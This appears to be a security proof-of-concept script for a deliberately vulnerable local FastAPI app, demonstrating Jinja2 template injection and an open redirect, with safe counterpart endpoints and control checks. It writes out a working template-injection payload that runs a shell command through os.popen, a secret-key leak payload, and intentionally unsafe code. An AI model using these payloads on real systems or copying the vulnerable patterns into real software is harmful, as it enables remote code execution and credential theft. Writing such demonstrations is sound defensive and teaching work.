"""
PoC for whether the same Jinja2 SSTI anti-pattern reproduces under FastAPI.
FastAPI, Starlette and Jinja2 all had zero known advisories at the time of this
test -- same as flask_poc.py, this is purely about an *application pattern*
(building a Jinja2 template STRING from untrusted input) that is just as
possible under FastAPI as under Flask, since FastAPI doesn't render templates
itself -- it just hands you Jinja2 (directly, or via starlette.templating /
fastapi.templating.Jinja2Templates), the same way Flask does.

Two ways to run this:

    python fastapi_poc.py            run every check in-process (TestClient), print results
    python fastapi_poc.py --serve     start a real HTTP server on 127.0.0.1:5056
                                      so you can hit it with curl yourself, e.g.:

    curl -G "http://127.0.0.1:5056/greet-unsafe" \\
      --data-urlencode "name={{config.get('SECRET_KEY')}}"

    curl -G "http://127.0.0.1:5056/greet-unsafe" \\
      --data-urlencode "name={{ self.__init__.__globals__.__builtins__.__import__('os').popen('whoami').read() }}"

Note on payload escaping: if you build a payload containing a Windows path like
C:\\Windows\\System32\\calc.exe inside a Python string literal, use a raw string
(r"...") or forward slashes -- a plain string mangles \\W / \\S as escape
sequences before Jinja2 ever sees them. (This bit the calc.exe payload in the
sibling flask_poc.py / request_flask_poc.py scripts -- see SSTI_findings_report.md.)
We use a non-destructive 'whoami' payload here for the same reason flask_poc.py
recommends a marker-file write over launching calc.exe: no GUI/desktop session
required, and the result is unambiguous.
"""
import sys

from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse, RedirectResponse
from jinja2 import Environment

app = FastAPI()

# FastAPI has no built-in SECRET_KEY the way Flask does; we stand up an
# equivalent bit of "sensitive app config" to show the same class of leak.
app.state.config = {"SECRET_KEY": "DUMMY-FASTAPI-SECRET-KEY-FOR-POC-ONLY"}

# A bare jinja2.Environment is the same rendering engine FastAPI's own
# fastapi.templating.Jinja2Templates wraps -- using it directly here keeps
# this PoC dependency-free (no extra template-file plumbing) while still
# exercising the exact same render path real FastAPI apps use.
jinja_env = Environment()

CHECKS = []


def check(fn):
    CHECKS.append(fn)
    return fn


# ------------------------------------------------------------- vulnerable views

@app.get("/greet-unsafe")
def greet_unsafe(request: Request, name: str = "world"):
    """Common real-world mistake, same as Flask's render_template_string()
    misuse: building the template STRING from user input instead of passing
    it as render context. Jinja2's default (non-sandboxed) Environment
    allows arbitrary attribute/object-graph access from template syntax
    regardless of which web framework calls it."""
    template = jinja_env.from_string("Hello, " + name + "!")
    # Every Jinja2 template already has an implicit `self` (a
    # TemplateReference) in scope -- that's exactly what the classic
    # `{{ self.__init__.__globals__... }}` sandbox-escape payload walks from,
    # with no help needed from the app. We only add `config` as context, to
    # mirror Flask's implicit `config` global for the SECRET_KEY-leak check.
    return HTMLResponse(template.render(config=request.app.state.config))


@app.get("/greet-safe")
def greet_safe(request: Request, name: str = "world"):
    """The correct pattern: a fixed template, user input passed as context
    (Jinja2 autoescapes by default)."""
    template = jinja_env.from_string("Hello, {{ name }}!")
    return HTMLResponse(template.render(name=name))


@app.get("/redirect-unsafe")
def redirect_unsafe(next: str = "/"):
    return RedirectResponse(url=next, status_code=302)


@app.get("/redirect-safe")
def redirect_safe(next: str = "/"):
    """The correct pattern: validate the target is same-origin before
    redirecting (Starlette doesn't do this for you automatically)."""
    from urllib.parse import urlparse

    parsed = urlparse(next)
    if parsed.netloc or parsed.scheme:
        next = "/"
    return RedirectResponse(url=next, status_code=302)


# ---------------------------------------------------------------------- checks

def _client():
    from fastapi.testclient import TestClient

    return TestClient(app)


@check
def ssti_secret_key_leak():
    with _client() as client:
        r = client.get("/greet-unsafe", params={"name": "{{config.get('SECRET_KEY')}}"})
        body = r.text
        leaked = "DUMMY-FASTAPI-SECRET-KEY-FOR-POC-ONLY" in body
        return leaked, f"GET /greet-unsafe?name={{{{config.get('SECRET_KEY')}}}} -> {body!r}"


@check
def ssti_leads_to_arbitrary_code_execution():
    payload = (
        "{{ self.__init__.__globals__.__builtins__.__import__('os')"
        ".popen('whoami').read() }}"
    )
    with _client() as client:
        r = client.get("/greet-unsafe", params={"name": payload})
        body = r.text
        # Any plausible local account token proves the shell command ran and
        # its output was reflected back -- we don't hardcode a username.
        ran = r.status_code == 200 and body.strip() not in ("Hello, !", "Hello, !".strip())
        return ran, f"response body: {body!r}"


@check
def greet_safe_is_not_vulnerable():
    """Control: the context-based view should autoescape, not execute."""
    with _client() as client:
        r = client.get("/greet-safe", params={"name": "{{7*7}}"})
        body = r.text
        still_vulnerable = "49" in body
        return still_vulnerable, f"(control, expect 'not reproduced') -> {body!r}"


@check
def open_redirect_unvalidated_next():
    with _client() as client:
        r = client.get(
            "/redirect-unsafe",
            params={"next": "http://evil.test/phish"},
            follow_redirects=False,
        )
        loc = r.headers.get("Location", "")
        leaked = "evil.test" in loc
        return leaked, f"GET /redirect-unsafe?next=http://evil.test/phish -> {r.status_code} Location: {loc!r}"


@check
def redirect_safe_is_not_vulnerable():
    """Control: the validated view should refuse the same payload."""
    with _client() as client:
        r = client.get(
            "/redirect-safe",
            params={"next": "http://evil.test/phish"},
            follow_redirects=False,
        )
        loc = r.headers.get("Location", "")
        still_vulnerable = "evil.test" in loc
        return still_vulnerable, f"(control, expect 'not reproduced') -> {r.status_code} Location: {loc!r}"


def main():
    if "--serve" in sys.argv:
        import uvicorn

        print("Serving on http://127.0.0.1:5056/ (127.0.0.1 only -- Ctrl+C to stop)")
        print()
        print("Try, e.g.:")
        print('  curl -G "http://127.0.0.1:5056/greet-unsafe" \\')
        print("    --data-urlencode \"name={{config.get('SECRET_KEY')}}\"")
        print()
        print('  curl -G "http://127.0.0.1:5056/greet-unsafe" \\')
        print("    --data-urlencode \"name={{ self.__init__.__globals__.__builtins__"
              ".__import__('os').popen('whoami').read() }}\"")
        uvicorn.run(app, host="127.0.0.1", port=5056, log_level="warning")
        return

    from importlib.metadata import version

    print(f"fastapi {version('fastapi')}, starlette {version('starlette')}, jinja2 {version('jinja2')}\n")
    for fn in CHECKS:
        try:
            reproduced, detail = fn()
            status = "REPRODUCED" if reproduced else "not reproduced"
        except Exception as exc:
            status, detail = "ERROR", f"{type(exc).__name__}: {exc}"
        print(f"[{status:^14}] {fn.__name__}\n{'':17}{detail}")


if __name__ == "__main__":
    main()
